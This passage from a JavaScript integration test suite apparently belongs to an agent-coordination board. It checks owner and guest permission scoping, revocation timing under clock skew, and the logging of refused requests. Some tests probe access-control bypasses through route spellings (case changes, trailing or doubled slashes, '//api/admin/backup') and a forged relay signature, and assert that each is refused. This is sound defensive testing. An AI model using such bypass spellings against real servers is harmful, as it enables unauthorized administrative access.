      eq([v.d.permission.answerable, v.j.queue.some((q) => q.agent === 'gdev'), v.j.needs.find((n) => n.agent === 'gdev')?.type, v.j.needs.find((n) => n.agent === 'gdev')?.answerable],
        [true, true, 'question', true], 'the guest\'s agent\'s question, to the owner: answerable, on its queue and its Needs you as a question');
      const answer = async (agent, rid, p) => json(await fetch(`${B}/api/floor/answer`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent, request_id: rid, answers: [{ choose: [1] }] }) }));
      let r = await answer('gdev', 'gq-1');
      eq(r.status, 200, 'the owner at the keyboard answers the guest\'s agent\'s question');
      const sent = (await work('op_g~mac', guest())).find((w) => w.kind === 'answer');
      eq(sent?.payload?.answers, { 'Which way?': 'Left' }, 'and the answer goes to the guest\'s host as the tool\'s answers');
      r = await answer('gdev', 'gq-1', guest());
      eq([r.status, r.body.code, r.body.by, r.body.error], [409, 'answered', 'Chris', 'Chris answered this first.'], 'the guest answering it second: told who answered first, not an error');
      v = await view(guest(), 'gdev');
      eq([v.d.answered?.request_id, v.d.answered?.by], ['gq-1', 'Chris'], 'and the desk says who answered its last prompt');
      // The owner's agent's question, answered by the guest.
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'ask', channel: 'open-floor', agent: 'odev', request_id: 'q-own', gone: true }] }) });
      await ev('h-own', 'odev', 'oq-1', null);
      v = await view(guest(), 'odev');
      eq([v.d.permission.request_id, v.d.permission.answerable, v.j.needs.find((n) => n.agent === 'odev')?.type, v.j.channels.find((c) => c.channel === 'open-floor').awaiting >= 1],
        ['oq-1', true, 'question', true], 'the owner\'s agent\'s question, to the guest: answerable, and it needs the guest too');
      eq(await act('/api/floor/permission', { channel: 'open-floor', agent: 'odev', request_id: 'oq-1', decision: 'cancel' }, guest()), 'desk_not_yours', 'Cancel on it stays the owner\'s (it stops the turn)');
      r = await answer('odev', 'oq-1', guest());
      eq(r.status, 200, 'the guest answers the owner\'s agent\'s question');
      eq((await work('h-own')).find((w) => w.kind === 'answer')?.payload?.answers, { 'Which way?': 'Left' }, 'and it reaches the owner\'s host');
      const acts = JSON.stringify((await (await fetch(`${B}/api/activity?limit=50&channel=open-floor`)).json()).rows ?? []);
      assert(acts.includes('Gail (remote)') && acts.includes('permission.answered'), 'the activity feed says the guest answered it');
      eq((await view(null, 'odev')).d.answered?.by, 'Gail', 'and the owner\'s floor says Gail answered it');
      // QA task 453, read on a real Claude Code (answer-probe.sh): the
      // plugin's next hook (PreToolUse, Stop) arrives within seconds, and it
      // used to delete the record desk.answered is read from, so "Answered by
      // Gail." never reached another screen. The record stays; an
      // answer_failed after the work landed still re-offers nothing.
      const hookOwn = (e) => fetch(`${B}/api/ingest`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, 'x-channel': 'open-floor', 'x-agent': 'odev' },
        body: JSON.stringify({ channel: 'open-floor', agent: 'odev', session_id: 's-odev', cwd: '/o/odev', hook_event_name: e }) });
      eq((await hookOwn('Stop')).status, 200, 'the fixture: the owner\'s agent\'s plugin reports its turn ended (the work after the answer)');
      eq((await view(null, 'odev')).d.answered?.by, 'Gail', 'desk.answered outlives the work that proves the answer landed');
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY },
        body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'error', channel: 'open-floor', agent: 'odev', session_id: 's-odev', code: 'answer_failed', message: 'probe' }] }) });
      eq((await view(null, 'odev')).d.permission?.request_id ?? null, null, 'and an answer_failed after that work does not put the answered question back');
      // The queue is the viewer's: another operator's agent's error is not
      // on it, a question is (QA, 0.17.5 round, I7: the error guard survived).
      const hostEv = (events) => fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events }) });
      // A question the guest may answer stands on the desk too, so only the
      // error guard keeps the error off the guest's queue.
      await ev('h-own', 'odev', 'oq-2', null);
      await hostEv([{ type: 'error', channel: 'open-floor', agent: 'odev', session_id: 's-odev', code: 'probe_stands', message: 'a stand-in error that stands' }]);
      eq((await view(guest(), 'odev')).d.permission?.answerable, true, 'the fixture: a question the guest may answer stands on the owner\'s agent');
      const qOf = async (p) => ((await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json()).queue ?? []).filter((q) => q.agent === 'odev').map((q) => q.kind);
      eq([await qOf(null), await qOf(guest())], [['error'], []], 'the owner\'s agent\'s error: on the owner\'s queue, not on the guest\'s');
      await hostEv([{ type: 'ask', channel: 'open-floor', agent: 'odev', request_id: 'oq-2', gone: true }, { type: 'state', channel: 'open-floor', agent: 'odev', session_id: 's-odev', state: 'working' }, { type: 'state', channel: 'open-floor', agent: 'odev', session_id: 's-odev', state: 'idle' }]);
      eq(await qOf(null), [], 'the fixture: a turn that starts ends the error');
      // The fixture: the owner's Write permission stands again for the rows after.
      await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY },
        body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'ask', channel: 'open-floor', agent: 'odev', session_id: 's-odev', request_id: 'q-own', kind: 'permission', tool: 'Write', tool_input: { file_path: 'x' }, summary: 'Write: x', options: [{ n: 1, text: 'Yes' }, { n: 3, text: 'No' }] }] }) });
    }
    assert(await act('/api/floor/interrupt', { channel: 'open-floor', agent: 'gdev' }, guest()) !== 'desk_not_yours', 'the guest stops its own agent');
    eq(await act('/api/floor/chat', { channel: 'open-floor', agent: 'odev', text: '/model sonnet' }, guest()), 'desk_not_yours', 'a /model from the guest to the owner\'s agent: refused');
    eq(await act('/api/floor/chat', { channel: 'open-floor', agent: 'odev', text: '/compact' }, guest()), 'desk_not_yours', 'any command from the guest to the owner\'s agent: refused');
    // A nudge runs both ways (costmo, 2026-12-02: "And the other way too.
    // That is desired behavior"); it sends an agent to its own mail. Task
    // 416 had refused it (desk_not_yours).
    assert(await act('/api/floor/nudge', { channel: 'open-floor', agent: 'odev' }, guest()) !== 'desk_not_yours', 'a nudge from the guest to the owner\'s agent: not refused as another operator\'s');
    assert(await act('/api/floor/nudge', { channel: 'open-floor', agent: 'gdev' }, owner()) !== 'desk_not_yours', 'nor the owner\'s, relayed, to the guest\'s');
    eq(await act('/api/floor/nudge', { channel: 'private' }, guest()), 'relay_guest_scope', 'nudge all on a floor outside the guest\'s card: refused');
    // A guest's bell keeps a person's quiet time (0.17.4, QA's C3: 30 presses
    // from a guest's window were 33 queued "From Gail: nudge" turns).
    {
      const bell = async (p) => (await json(await fetch(`${B}/api/floor/nudge`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev' }) }))).body;
      eq((await bell()).nudged, ['gdev'], 'the fixture: the owner at the keyboard rings gdev\'s bell');
      const again = [await bell(guest()), await bell(guest()), await bell(guest())];
      eq(again.map((r) => [r.none ?? false, r.nudged]), [[true, []], [true, []], [true, []]], 'a guest\'s bell inside the quiet time sends nothing, however often it is pressed');
      eq((await bell(owner())).nudged, ['gdev'], 'the owner\'s own bell still rings when pressed');
      // QA's 0.17.4 carry-overs, 0.17.5 round. Another operator's bell
      // reaches the agent as a nudge, said as one; and the word typed into
      // chat by a guest keeps the same quiet time as its bell.
      const texts = (await work('op_g~mac', guest())).filter((w) => w.kind === 'chat').map((w) => w.payload?.text);
      eq(texts.at(-1), 'nudge — from Chris, who rang your bell on the board: poll your board messages and list your open tasks, then act on what is yours.', 'the owner\'s bell on the guest\'s agent reaches it as a nudge, first word first, with who rang it');
      const typed = async (p) => json(await fetch(`${B}/api/floor/chat`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev', text: 'nudge' }) }));
      const g = await typed(guest());
      eq([g.status, g.body?.code, g.body?.agent, typeof g.body?.retry_in_s], [409, 'nudge_quiet', 'gdev', 'number'], 'the word typed into chat by a guest inside the quiet time: refused, with when it may ring again');
      eq((await work('op_g~mac', guest())).filter((w) => w.kind === 'chat').length, 0, 'and nothing reaches the agent');
      eq((await typed(guest())).body?.code, 'nudge_quiet', 'however often it is typed');
      eq((await typed(owner())).status, 200, 'the owner typing it is not held to it, as with his bell');
      await work('op_g~mac', guest());
      // QA's re-measure (0.17.5): the same word through a room, and with a file.
      const room = (await json(await fetch(`${B}/api/floor/meeting`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agents: ['gdev'], hold: true }) }))).body?.room;
      assert(!!room?.id, 'the fixture: a meeting with the guest\'s agent in it', JSON.stringify(room));
      const rs = await json(await fetch(`${B}/api/floor/meeting/send`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(guest()) }, body: JSON.stringify({ id: room.id, text: 'nudge' }) }));
      eq(rs.body?.send?.results?.map((x) => [x.agent, x.ok, x.code]), [['gdev', false, 'nudge_quiet']], 'a guest\'s "nudge" sent to a room inside the quiet time: refused on that desk, in the room\'s results');
      const said = (w) => w.kind === 'chat' && !String(w.payload?.text ?? '').startsWith('<meeting-room>');  // the room's own notices are not the word
      eq((await work('op_g~mac', guest())).filter(said).length, 0, 'and nothing reaches the agent from the room either');
      await fetch(`${B}/api/floor/meeting/end`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: room.id, final: true }) });
      // With a file it is a message, not the bell: neither held to the quiet
      // time nor said as a bell.
      await fetch(`${B}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...sign(guest()) }, body: JSON.stringify({ host_id: 'op_g~mac', name: 'gails-mac', protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, files: true, uploads: true, desks: [{ channel: 'open-floor', agent: 'gdev', cwd: '/g/gdev' }] }) });
      const upload = async () => (await json(await fetch(`${B}/api/floor/upload?name=a.txt&type=text%2Fplain`, { method: 'POST', headers: { 'content-type': 'text/plain' }, body: 'x' }))).body?.id;
      const withFile = async (p) => json(await fetch(`${B}/api/floor/chat`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev', text: 'nudge', files: [await upload()] }) }));
      eq((await withFile(guest())).status, 200, 'the word with a file attached, from a guest inside the quiet time: taken, it is a message');
      eq((await withFile(owner())).status, 200, 'the fixture: the owner sends the word with a file');
      const sentWith = (await work('op_g~mac', guest())).filter(said).map((w) => w.payload?.text);
      eq(sentWith, ['nudge', 'From Chris:\n\nnudge'], 'and it is said as a message, never as a bell: the guest\'s own words to its agent as typed, the owner\'s with his From line');
    }
    // A guest cut from the header's people comes back with its first request
    // signed after the cut (QA's re-measure of 0.17.4; service-dev, msg 6654:
    // a plan renewing, sharing back on and a re-join after a revoke send the
    // board no notice, the service just admits the guest again). A request
    // signed before the cut was in flight, and is not the guest coming back.
    {
      const people = async () => ((await (await fetch(`${B}/api/floor`)).json()).guests ?? []).map((g) => g.op);
      const access = (op, body) => fetch(`${B}/api/relay/access`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ op, ...body }) }).then(json);
      const pz = (iat) => guest({ op: 'op_pz', name: 'Paz', ...(iat ? { iat } : {}) });
      eq((await json(await reg('op_pz~mac', [], pz()))).status, 200, 'the fixture: a guest\'s host registers');
      assert((await people()).includes('op_pz'), 'the fixture: the guest is listed');
      const before = Date.now() - 1000;
      eq((await access('op_pz', { buildings: [], paused: true })).status, 200, 'the fixture: the service pauses its access');
      eq((await people()).includes('op_pz'), false, 'paused: it leaves the list at once');
      eq((await json(await reg('op_pz~mac', [], pz(before)))).status, 200, 'the fixture: a register signed before the pause arrives after it');
      eq((await people()).includes('op_pz'), false, 'a request signed before the cut does not bring it back');
      await sleep(5);
      eq((await json(await reg('op_pz~mac', [], pz()))).status, 200, 'the fixture: renewed, its host registers again (no notice from the service)');
      eq((await people()).includes('op_pz'), true, 'a paused guest whose host registers again is listed again: renewal sends no grant');
      const rv = (iat) => guest({ op: 'op_rv', name: 'Rev', ...(iat ? { iat } : {}) });
      eq((await json(await reg('op_rv~mac', [], rv()))).status, 200, 'the fixture: another guest\'s host registers');
      const before2 = Date.now() - 1000;
      eq((await access('op_rv', { buildings: [] })).status, 200, 'the fixture: the service revokes its card');
      eq((await json(await reg('op_rv~mac', [], rv(before2)))).status, 200, 'the fixture: its host\'s register, signed before the revoke, arrives after it');
      eq((await people()).includes('op_rv'), false, 'a revoked guest is not listed again by a request it sent before the revoke');
      await sleep(5);
      await fetch(`${B}/api/floor`, { headers: hdr(rv()) });
      eq((await people()).includes('op_rv'), true, 're-invited and joined again (the same op; the service sends no notice), it is listed from its first new request');
      // QA's 0.17.4 carry-overs (K1, and a guest's clock), 0.17.5 round.
      const eqp = (iat) => guest({ op: 'op_eq', name: 'Eq', ...(iat ? { iat } : {}) });
      // Signed a second back, a lag within the slack: signed now, it read as a
      // lead of 1 ms whenever this process's clock ran ahead of the board's
      // (on Windows two Node processes' Date.now() can sit 1–2 ms apart), and
      // that lead took "a millisecond after" back to the cut (O2, 0.19.8).
      await fetch(`${B}/api/floor`, { headers: hdr(eqp(Date.now() - 1000)) });
      const cutEq = (await access('op_eq', { buildings: [] })).body?.cut_at;
      eq(typeof cutEq, 'number', 'the fixture: a revoke says when its cut is');
      await sleep(5);
      await fetch(`${B}/api/floor`, { headers: hdr(eqp(cutEq)) });
      eq((await people()).includes('op_eq'), false, 'a request signed in the very millisecond of the cut does not lift it (K1)');
      await fetch(`${B}/api/floor`, { headers: hdr(eqp(cutEq + 1)) });
      eq((await people()).includes('op_eq'), true, 'one signed a millisecond after it does');
      const LEAD = 4 * 60_000;
      const fast = (signedAt) => guest({ op: 'op_fast', name: 'Fast', iat: signedAt + LEAD });
      await fetch(`${B}/api/floor`, { headers: hdr(fast(Date.now())) });
      assert((await people()).includes('op_fast'), 'the fixture: a guest whose clock runs four minutes fast is listed');
      const cutFast = (await access('op_fast', { buildings: [] })).body?.cut_at;
      await fetch(`${B}/api/floor`, { headers: hdr(fast(cutFast - 2000)) });
      eq((await people()).includes('op_fast'), false, 'its request signed two seconds before the cut (by its fast clock, four minutes "after") does not lift it');
      await sleep(30);
      await fetch(`${B}/api/floor`, { headers: hdr(fast(Date.now())) });
      eq((await people()).includes('op_fast'), true, 'one it signs after the cut does');
      // QA's owed item on #79: a slow clock was missing from the people until
      // it passed the cut. Its measured lag counts now, beyond a 3 s slack.
      const LAG = 4 * 60_000;
      const slow = (signedAt) => guest({ op: 'op_slow', name: 'Slow', iat: signedAt - LAG });
      await fetch(`${B}/api/floor`, { headers: hdr(slow(Date.now())) });
      assert((await people()).includes('op_slow'), 'the fixture: a guest whose clock runs four minutes slow is listed');
      const cutSlow = (await access('op_slow', { buildings: [] })).body?.cut_at;
      await fetch(`${B}/api/floor`, { headers: hdr(slow(cutSlow - 2000)) });
      eq((await people()).includes('op_slow'), false, 'its request signed two seconds before the cut does not lift it');
      await sleep(3300);
      await fetch(`${B}/api/floor`, { headers: hdr(slow(Date.now())) });
      eq((await people()).includes('op_slow'), true, 'and one it signs after the cut lifts it seconds later, not when its clock passes the cut four minutes on');
      // A slow transit is not a slow clock: half a second on the way is
      // within the slack, so a request signed just before the cut and slow
      // to arrive still never lifts it.
      const tr = (iat) => guest({ op: 'op_tr', name: 'Transit', iat });
      await fetch(`${B}/api/floor`, { headers: hdr(tr(Date.now() - 500)) });
      const cutTr = (await access('op_tr', { buildings: [] })).body?.cut_at;
      await fetch(`${B}/api/floor`, { headers: hdr(tr(cutTr - 200)) });
      eq((await people()).includes('op_tr'), false, 'a guest whose requests take half a second to arrive is not credited that as a lag: one signed just before the cut does not lift it');
    }
    // An agent's face and whether it is drawn are its own operator's (0.17.3;
    // costmo: "disallow remote users from editing an owner's avatar (and the
    // other way)", and the other tools in that card).
    eq(await act('/api/floor/profile', { channel: 'open-floor', agent: 'odev', persona: 'Stolen' }, guest()), 'desk_not_yours', 'the guest cannot change the owner\'s agent\'s name or avatar');
    eq(await act('/api/floor/profile', { channel: 'open-floor', agent: 'gdev', shirt: 'nope' }, owner()), 'desk_not_yours', 'nor the owner, relayed, the guest\'s');
    eq(await act('/api/floor/profile', { channel: 'open-floor', agent: 'gdev', persona: 'Mine now' }), 'desk_not_yours', 'nor the owner at the keyboard');
    eq((await json(await fetch(`${B}/api/floor/profile`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(guest()) }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev', persona: 'Gail\'s dev' }) }))).status, 200, 'the guest names its own agent');
    eq((await json(await fetch(`${B}/api/floor/profile`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agent: 'odev', persona: 'Owner\'s dev' }) }))).status, 200, 'and the owner his');
    eq(await act('/api/admin/desk/hide', { channel: 'open-floor', agent: 'gdev' }), 'desk_not_yours', 'the owner cannot hide the guest\'s agent from the floor (the guest never reaches /api/admin at all)');
    eq((await json(await fetch(`${B}/api/admin/desk/show`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev' }) }))).status, 200, 'show stays open, so a desk hidden before this rule still comes back');
    // QA's 0.17.3 reader: F1, the older rename route; F2, a route spelled in
    // another case, with a trailing slash or a doubled slash, which Express
    // routes and the exact-path checks did not see (src/server.js,
    // canonicalPath). Each with the spelling that was let through.
    eq(await act('/api/floor/persona', { channel: 'open-floor', agent: 'odev', persona: 'Stolen' }, guest()), 'desk_not_yours', 'F1: the guest cannot rename the owner\'s agent through /api/floor/persona either');
    eq(await act('/api/floor/persona', { channel: 'open-floor', agent: 'gdev', persona: 'Mine now' }), 'desk_not_yours', 'F1: nor the owner at the keyboard the guest\'s');
    // One board log line per refused relayed request (0.17.4, QA's carry-over).
    {
      const mark = relayed.out.text.length;
      await act('/API/floor/Interrupt/', { channel: 'open-floor', agent: 'odev' }, guest());
      await fetch(`${B}/api/floor`, { headers: { 'x-orch-relay': 'bm90LXNpZ25lZA', 'x-orch-relay-sig': 'ab' } });
      await act('/api/floor/interrupt', { channel: 'open-floor', agent: 'gdev' });
      await sleep(200);
      const lines = relayed.out.text.slice(mark).split('\n').filter((l) => / refused /.test(l));
      eq(lines.map((l) => l.replace(/^.*? refused /, '')), ['guest POST /api/floor/interrupt desk_not_yours', 'relay GET /api/floor relay_bad_signature'], 'a refused relayed request is one line: the role, the route as routed, the code; a bad signature says relay; a refusal at the keyboard is not a relayed one');
      // 0.17.6: every board line carries a UTC time after its tag (src/log.js).
      const TIMED = /^\[orchestratinator\] \d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z refused /;
      eq(lines.map((l) => TIMED.test(l)), [true, true], 'each carries a UTC time after its tag, the scope\'s refusal and the relay\'s alike');
      const at = lines.map((l) => Date.parse(l.split(' ')[1]));
      assert(at.every((t) => Math.abs(Date.now() - t) < 60_000), 'and the time is the moment it was written', JSON.stringify(at));
      eq(/^\[orchestratinator\] \d{4}-\d\d-\d\dT[\d:.]+Z MCP {7}http:/m.test(relayed.out.text), true, 'and so does a line written at the board\'s start, by the same rule');
    }
    // A face is the agent's name's on every floor (0.17.4, QA's carry-over):
    // a guest naming, from its shared floor, an agent that has no desk there
    // but is the owner's elsewhere (here one he runs over MCP alone, on his
    // private floor) changed it everywhere. Each spelling the routes file.
    {
      const init = await mcpPost(B, 'private', 'pdev', { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } });
      const sid = init.headers.get('mcp-session-id'); await init.text();
      await (await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'private', 'x-agent': 'pdev', 'mcp-session-id': sid }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'whoami', arguments: {} } }) })).text();
      for (const [path, agent] of [['/api/floor/profile', 'pdev'], ['/api/floor/persona', 'pdev'], ['/API/floor/Profile/', 'pdev'], ['/api/floor/profile', ' pdev '], ['/api/floor//persona', '\tpdev']]) {
        eq(await act(path, { channel: 'open-floor', agent, persona: 'Stolen' }, guest()), 'desk_not_yours', `a guest naming the owner's MCP-only agent from its shared floor: ${path} ${JSON.stringify(agent)} refused`);
      }
      eq(await act('/api/floor/profile', { channel: 'open-floor', agent: 'nobody-here', persona: 'Mine' }, guest()), 'desk_not_yours', 'a guest naming an agent nobody holds: refused, it is no desk of its own');
      eq((await json(await fetch(`${B}/api/floor/profile`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'private', agent: 'pdev', persona: 'Pat' }) }))).status, 200, 'the owner at the keyboard names his own MCP-only agent');
      eq((await json(await fetch(`${B}/api/floor/profile`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(guest()) }, body: JSON.stringify({ channel: 'open-floor', agent: 'gdev', persona: 'Gail\'s dev' }) }))).status, 200, 'and the guest still names its own');
      // The name is the guest's on its floor and the owner's on another (an
      // agent he runs over MCP alone): the face is both, so neither changes it.
      const init2 = await mcpPost(B, 'private', 'gdev', { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } });
      const sid2 = init2.headers.get('mcp-session-id'); await init2.text();
      await (await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'private', 'x-agent': 'gdev', 'mcp-session-id': sid2 }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'whoami', arguments: {} } }) })).text();
      eq(await act('/api/floor/profile', { channel: 'open-floor', agent: 'gdev', persona: 'Gail\'s again' }, guest()), 'desk_not_yours', 'a name the guest holds on its floor and the owner on another: the guest cannot change its face, which is the owner\'s agent\'s too');
    }
    eq(await act('/api/floor/Profile', { channel: 'open-floor', agent: 'odev', persona: 'Stolen' }, guest()), 'desk_not_yours', 'F2: /api/floor/Profile from the guest on the owner\'s agent: refused');
    eq(await act('/api/floor/profile/', { channel: 'open-floor', agent: 'odev', persona: 'Stolen' }, guest()), 'desk_not_yours', 'F2: /api/floor/profile/ (a trailing slash): refused');
    eq(await act('/api/floor//profile', { channel: 'open-floor', agent: 'odev', persona: 'Stolen' }, guest()), 'desk_not_yours', 'F2: /api/floor//profile (a doubled slash): refused');
    eq(await act('/API/admin/desk/hide', { channel: 'open-floor', agent: 'odev' }, guest()), 'relay_guest_scope', 'F2: /API/admin/desk/hide from the guest: refused as administration');
    eq(await act('/api/admin/desk/Hide', { channel: 'open-floor', agent: 'gdev' }), 'desk_not_yours', 'F2: /api/admin/desk/Hide from the owner at the keyboard on the guest\'s agent: refused');
    {
      const get = async (path, p) => { const r = await fetch(`${B}${path}`, { headers: p ? hdr(p) : {} }); return [r.status, (await r.json().catch(() => null))?.code ?? null]; };
      eq(await get('/API/admin/backup', guest()), [403, 'relay_guest_scope'], 'F2: GET /API/admin/backup from the guest: refused, no backup');
      eq(await get('/api/admin/backup/', guest()), [403, 'relay_guest_scope'], 'F2: GET /api/admin/backup/ from the guest: refused');
      eq(await get('//api/admin/backup', guest()), [403, 'relay_guest_scope'], 'F2: GET //api/admin/backup from the guest: refused');
      eq((await get('/api/%61dmin/backup', guest()))[0], 404, 'F2: a %-encoded letter does not route at all');
      eq(await act('/API/floor/Signin', { channel: 'open-floor', agent: 'odev' }, owner()), 'relay_local_only', 'F2: the local-only list reads the same path: /API/floor/Signin relayed is refused as local only');
      eq((await json(await fetch(`${B}/API/floor/Profile/`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agent: 'odev', persona: 'Owner\'s dev' }) }))).status, 200, 'F2 control: the owner at the keyboard on its own agent, spelled /API/floor/Profile/, still reaches the route');
    }
    {
      const fl = await (await fetch(`${B}/api/floor`, { headers: hdr(guest()) })).json();
      const ds = fl.channels.find((c) => c.channel === 'open-floor').desks;
      assert(ds.some((d) => d.mine === false), 'the fixture: the guest\'s floor has the owner\'s agents on it');
      eq(ds.filter((d) => d.mine === false).map((d) => d.nudge.due), ds.filter((d) => d.mine === false).map((d) => d.nudge.waiting > 0 && !!d.nudge.ok && !d.hidden), 'and another operator\'s agent is due for this viewer exactly as its own would be: mail waiting and nudgeable (both ways)');
    }
    // Several desks at once (0.17.15): a new session and a model are the
    // desk's own operator's, desk by desk, whichever side asks; a floor
    // outside a guest's card is no floor to it.
    {
      const bulk = async (path, body, p) => (await json(await fetch(`${B}/api/floor/desks/${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }))).body;
      const codes = (r) => (r.results ?? []).map((x) => `${x.agent}:${x.ok ? 'ok' : x.code}`);
      eq(codes(await bulk('new', { channel: 'open-floor', agents: ['odev'] }, guest())), ['odev:desk_not_yours'], 'a guest asking a new session of the owner\'s agent: refused for that desk');
      eq(codes(await bulk('new', { channel: 'open-floor', agents: ['gdev'] }, owner())), ['gdev:desk_not_yours'], 'and the owner, relayed, of the guest\'s');
      eq(codes(await bulk('model', { channel: 'open-floor', agents: ['odev'], model: 'haiku' }, guest())), ['odev:desk_not_yours'], 'a guest setting the owner\'s agent\'s model: refused for that desk');
      eq(codes(await bulk('model', { channel: 'open-floor', agents: ['gdev'], effort: 'low' })), ['gdev:desk_not_yours'], 'nor the owner at the keyboard the guest\'s effort');
      eq(await act('/api/floor/desks/new', { channel: 'private', agents: ['odev'] }, guest()), 'relay_guest_scope', 'a floor outside the guest\'s card: refused');
    }
    // Auto-nudge (board.autopilot): who may switch an agent's is who may
    // ring its bell. Its state is said to both sides; a team's count and a
    // bulk call are the viewer's own agents.
    {
      const send = async (body, p) => (await json(await fetch(`${B}/api/floor/autopilot`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }))).body;
      const seen = async (p) => (await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json()).channels.find((c) => c.channel === 'open-floor');
      eq(await act('/api/floor/autopilot', { channel: 'open-floor', agent: 'odev', on: true }, guest()), 'desk_not_yours', 'a guest switching the owner\'s agent\'s auto-nudge: refused');
      eq(await act('/api/floor/autopilot', { channel: 'open-floor', agent: 'gdev', on: true }, owner()), 'desk_not_yours', 'nor the owner, relayed, the guest\'s');
      eq(await act('/api/floor/autopilot', { channel: 'open-floor', agent: 'gdev', on: true }), 'desk_not_yours', 'nor the owner at the keyboard');
      eq(await act('/api/floor/autopilot', { channel: 'private', on: true }, guest()), 'relay_guest_scope', 'a floor outside the guest\'s card: refused');
      const r = await send({ channel: 'open-floor', on: true }, guest());
      eq([r.changed, r.results.map((x) => x.agent)], [['gdev'], ['gdev']], 'a guest\'s "everyone" on a shared floor is its own agents, and the owner\'s are not touched');
      const g = await seen(guest());
      const o = await seen();
      eq([g.desks.find((d) => d.agent === 'gdev').autopilot.on, o.desks.find((d) => d.agent === 'gdev').autopilot.on, o.desks.find((d) => d.agent === 'odev').autopilot.on], [true, true, false], 'and both sides read the same state for each agent');
      eq([g.autopilot.on, g.autopilot.of, o.autopilot.on], [1, g.desks.filter((d) => d.mine !== false && d.hosted).length, 0], 'each side\'s count is its own agents: the guest\'s one is on, none of the owner\'s');
      const named = await send({ channel: 'open-floor', on: true, agents: ['odev', 'gdev'] }, guest());
      eq(named.results.map((x) => [x.agent, x.code ?? null]), [['odev', 'desk_not_yours'], ['gdev', null]], 'naming the owner\'s agent in a bulk call skips it, with the code');
      await send({ channel: 'open-floor', on: false }, guest());
    }
    // Needs you (board.mobile, "needs"): the list is the viewer's own, and
    // its routes resolve keys against that list, so nobody marks another
    // operator's row read or nudges it by naming its key.
    {
      const needs = async (p) => (await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json()).needs;
      const send = async (path, body, p) => (await json(await fetch(`${B}${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }))).body;
      const own = (await needs()).find((n) => n.agent === 'odev');
      eq([own?.type, own?.request_id, (await needs(guest())).some((n) => n.agent === 'odev')], ['permission', 'q-own', false], 'the owner\'s prompt is on the owner\'s Needs you list and not on the guest\'s');
      eq((await send('/api/floor/needs/read', { keys: [own.key] }, guest())).skipped, [{ key: own.key, code: 'gone' }], 'a guest naming the owner\'s row to Mark as read marks nothing: it is no row of its own');
      eq((await send('/api/floor/nudge', { keys: [own.key] }, guest())).none, true, 'nor does nudge by keys reach it');
      eq((await needs()).some((n) => n.key === own.key), true, 'and the owner\'s row still stands');
      eq(await act('/api/floor/needs/read', { channel: 'private' }, guest()), 'relay_guest_scope', 'Mark as read on a floor outside the guest\'s card: refused');
      // A guest marking the owner's nudge row read is refused by its route
      // (readRefusal), not by the row being gone (0.17.4, QA's C4: the row
      // above is a prompt's, which never reaches readRefusal).
      eq((await json(await reg('h-own', [{ channel: 'open-floor', agent: 'odev', cwd: '/o/odev' }, { channel: 'open-floor', agent: 'omail', cwd: '/o/omail' }]))).status, 200, 'the fixture: the owner\'s host runs a second agent');
      const call = async (agent, name, args) => {
